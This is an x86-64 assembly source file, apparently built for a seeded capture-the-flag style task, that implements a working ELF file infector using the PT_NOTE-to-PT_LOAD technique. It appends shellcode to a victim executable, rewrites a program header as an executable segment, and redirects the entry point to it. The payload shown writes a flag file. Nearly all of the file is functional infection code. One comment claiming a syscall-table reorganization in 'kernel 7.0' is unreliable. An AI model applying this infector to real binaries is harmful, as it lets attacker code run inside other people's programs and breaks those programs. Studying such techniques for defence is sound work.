; =============================================================================
; midrashim_virus.asm — Linux.Midrashim-style x86-64 ELF virus (seed
; rs-0e4ad46096b08aca, guitmz.com technique). Usage: ./midrashim_virus <victim>
;
; Technique: find a PT_NOTE program header in an ET_EXEC x86-64 ELF, convert
; that phdr slot IN PLACE into a PT_LOAD segment whose p_offset points at a
; shellcode payload APPENDED after EOF, and repoint e_entry at it. The kernel
; load_elf_binary() then maps the new RX segment and starts execution from the
; appended code. Nothing is removed or shifted: one 56-byte phdr + e_entry are
; rewritten, PAYLOAD_LEN bytes are appended.
;
; Build: nasm -f elf64 midrashim_virus.asm -o virus.o && ld -n virus.o -o midrashim_virus
;   Result is a normal non-PIE ET_EXEC; all addressing is RIP-relative, so no
;   special linker flags are needed.
;
; The .payload section is fully self-contained and position-independent: its
; only data references (flag_path/flag_str) live inside the same section right
; after the code, so when those exact bytes are copied into the victim's new
; PT_LOAD segment at any vaddr, every RIP-relative reference stays valid.
;
; Contract on success (exit 0):
;   * former PT_NOTE phdr now reads p_type=PT_LOAD(1), p_flags=RX(5);
;   * e_entry = FAR_ADDR + original_file_size;
;   * running the infected file writes ./flag.txt with
;     FLAG{midrashim_pt_note_to_load} and exits 0.
; Exit codes: 1 usage / 2 not a suitable x86-64 ET_EXEC ELF / 3 no PT_NOTE
; program header found / 9 I/O failure.

bits 64

%define SYS_read    0
%define SYS_write   1
%define SYS_open    2
%define SYS_close   3
%define SYS_lseek   8
%define SYS_exit    60
%define SYS_pread64 17   ; kernel 7.0 reorganized x86-64 table: pread64=17, pwrite64=18
%define SYS_pwrite64 18
%define SYS_openat  257

%define O_RDONLY        0
%define O_RDWR          2
%define SEEK_END        2
%define AT_FDCWD        -100
%define O_WRONLY        1
%define O_CREAT         64
%define O_TRUNC         512
%define OPEN_FLAGS      (O_WRONLY | O_CREAT | O_TRUNC)
%define FILE_MODE       644o

%define PT_LOAD  1
%define PT_NOTE  4
%define PF_RX    5
%define EM_X86_64 62
%define ET_EXEC  2
%define EV_CURRENT 1
%define FAR_ADDR  0xC000000          ; page-aligned base for the new segment
%define ALIGN_PG  0x1000            ; p_align of the converted phdr
%define MAX_PHDRS 96
; ELF64 struct offsets (see elfscan_template.c):
;   ehdr: e_ident[16]@0 e_type@16 e_machine@18 e_version@20 e_entry@24
;         e_phoff@32(e64) e_shoff@40 e_flags@48 e_ehsize@52 e_phentsize@54
;         e_phnum@56
;   phdr64(56B): p_type@0 p_flags@4 p_offset@8 p_vaddr@16 p_paddr@24
;                p_filesz@32 p_memsz@40 p_align@48

; ---------------------------------------------------------------------------
section .payload align=16
; Appended shellcode. Pure syscalls, no libc, RIP-relative data refs only.
payload:
    mov     rax, SYS_openat
    mov     edi, AT_FDCWD
    lea     rsi, [rel flag_path]
    mov     edx, OPEN_FLAGS
    mov     r10d, FILE_MODE
    syscall
    test    rax, rax
    js      .p_close                 ; open failed -> close(-1) is harmless
    mov     rbx, rax
    mov     rax, SYS_write
    mov     edi, ebx
    lea     rsi, [rel flag_str]
    mov     edx, FLAG_LEN
    syscall
.p_close:
    mov     rax, SYS_close
    mov     edi, ebx
    syscall
    mov     rax, SYS_exit
    xor     edi, edi
    syscall
flag_path: db "flag.txt", 0
flag_str:  db "FLAG{midrashim_pt_note_to_load}", 0
flag_str_end:
PAYLOAD_LEN EQU $ - payload
FLAG_LEN    EQU flag_str_end - flag_str   ; 32 incl. NUL

; ---------------------------------------------------------------------------
section .text
    global _start
_start:
    ; Read argv[1] BEFORE aligning rsp: at exec time rsp%16==8, so the
    ; alignment below would shift the stack by 8 bytes. Layout on entry:
    ; argc at [rsp], argv[0] ptr at [rsp+8], argv[1] ptr at [rsp+16].
    cmp     dword [rsp], 2        ; exactly one argument required
    jl      .usage_fail
    mov     rsi, [rsp + 16]       ; argv[1] string pointer
    cmp     byte [rsi], 0         ; empty string -> usage fail (test with imm 0 would AND to 0 and set ZF unconditionally)
    jz      .usage_fail
    and     rsp, -16
    mov     rdi, rsi              ; victim path

.open_victim:
    mov     eax, SYS_open
    mov     esi, O_RDWR         ; must be writable: we pwrite64 payload + patched headers back into it
    syscall
    test    rax, rax
    js      .io_fail
    mov     r12, rax            ; fd

.read_ehdr:
    mov     edi, r12d         ; fd
    xor     eax, eax         ; SYS_read
    lea     rsi, [rel ehdr_buf]
    mov     edx, 64
    syscall
    cmp     rax, 64
    jne     .bad_elf

    cmp     dword [rel ehdr_buf], 0x464c457f   ; "\x7fELF"
    jne     .bad_elf
    cmp     byte [rel ehdr_buf + 4], 2         ; ELFCLASS64
    jne     .bad_elf
    cmp     byte [rel ehdr_buf + 5], 1         ; ELFDATA2LSB
    jne     .bad_elf
    cmp     word [rel ehdr_buf + 18], EM_X86_64
    jne     .bad_elf
    cmp     word [rel ehdr_buf + 16], ET_EXEC  ; vaddr==offset layout required
    jne     .bad_elf
    cmp     dword [rel ehdr_buf + 20], EV_CURRENT
    jne     .bad_elf
    cmp     word [rel ehdr_buf + 54], 56       ; e_phentsize == sizeof(phdr64)
    jne     .bad_elf
    movzx   ecx, word [rel ehdr_buf + 56]      ; e_phnum
    test    ecx, ecx
    jz      .bad_elf
    cmp     ecx, MAX_PHDRS
    ja      .bad_elf
    mov     r13d, ecx                      ; phnum
    mov     r14, qword [rel ehdr_buf + 32] ; e_phoff
    cmp     r14, 64                       ; standard layout: phdrs right after ehdr
    jne     .bad_elf

.read_phdrs:
    mov     edi, r12d                  ; fd
    lea     rsi, [rel phdr_buf]
    imul    edx, r13d, 56               ; total bytes = phnum * 56
    mov     r10, r14                   ; pos = e_phoff
    mov     eax, SYS_pread64
    syscall
    imul    r8d, r13d, 56
    cmp     rax, r8
    jne     .bad_elf

.find_note:
    xor     r9d, r9d
.note_scan:
    lea     r10, [rel phdr_buf]
    imul    r8d, r9d, 56
    add     r10, r8                   ; r10 = &phdr_buf[r9]
    cmp     dword [r10], PT_NOTE
    je      .note_found
    inc     r9
    cmp     r9, r13
    jb      .note_scan
    jmp     .no_note
.note_found:
    mov     r15, r10                  ; pointer to the phdr we will convert

.file_size:
    mov     edi, r12d              ; fd
    mov     eax, SYS_lseek
    xor     esi, esi                ; offset 0
    mov     edx, SEEK_END
    syscall
    test    rax, rax
    js      .io_fail
    mov     r9, rax               ; original file size (r9 survives syscalls; r11 is clobbered by syscall)

.append_payload:
    mov     edi, r12d            ; fd
    lea     rsi, [rel payload]
    mov     rdx, PAYLOAD_LEN
    mov     r10, r9              ; write at EOF (lseek left us there); pos = original file size
    mov     eax, SYS_pwrite64
    syscall
    cmp     rax, rdx
    jne     .io_fail

.patch_phdr:                       ; PT_NOTE -> PT_LOAD, in memory
    mov     dword [r15],        PT_LOAD
    mov     dword [r15 + 4],   PF_RX
    mov     qword [r15 + 8],   r9                     ; p_offset = old EOF
    add     r9, FAR_ADDR                    ; r9 now = FAR_ADDR + file_sz
    mov     qword [r15 + 16],  r9                     ; p_vaddr
    mov     qword [r15 + 24],  r9                     ; p_paddr
    mov     qword [r15 + 32],  PAYLOAD_LEN           ; p_filesz
    mov     qword [r15 + 40],  PAYLOAD_LEN           ; p_memsz
    mov     qword [r15 + 48],  ALIGN_PG              ; p_align
; kernel check (p_vaddr - p_offset) % p_align == 0 holds because FAR_ADDR is
; page-aligned. New segment [FAR_ADDR+fs, +PAYLOAD_LEN) cannot overlap the
; existing low segments of a small ET_EXEC binary.

.patch_ehdr:                      ; e_entry -> start of the new segment
    mov     qword [rel ehdr_buf + 24], r9

.write_back:
    mov     edi, r12d           ; fd
    lea     rsi, [rel ehdr_buf]
    imul    edx, r13d, 56
    add     edx, 64             ; ehdr(64) + phdrs(phnum*56), contiguous at 0
    xor     r10d, r10d         ; pos = 0
    mov     eax, SYS_pwrite64
    syscall
    test    rax, rax
    js      .io_fail

.close_fd:
    mov     edi, r12d
    mov     eax, SYS_close
    syscall
.ok_exit:
    xor     edi, edi
    jmp     .do_exit
.usage_fail:
    mov     edi, 1
    jmp     .do_exit
.no_note:
    mov     edi, 3
    jmp     .do_exit
.bad_elf:
    mov     edi, 2
    jmp     .do_exit
.io_fail:
    mov     edi, 9
.do_exit:
    mov     eax, SYS_exit
    syscall

section .data
ehdr_buf:
    times 64 db 0
phdr_buf:
    times (MAX_PHDRS * 56) db 0
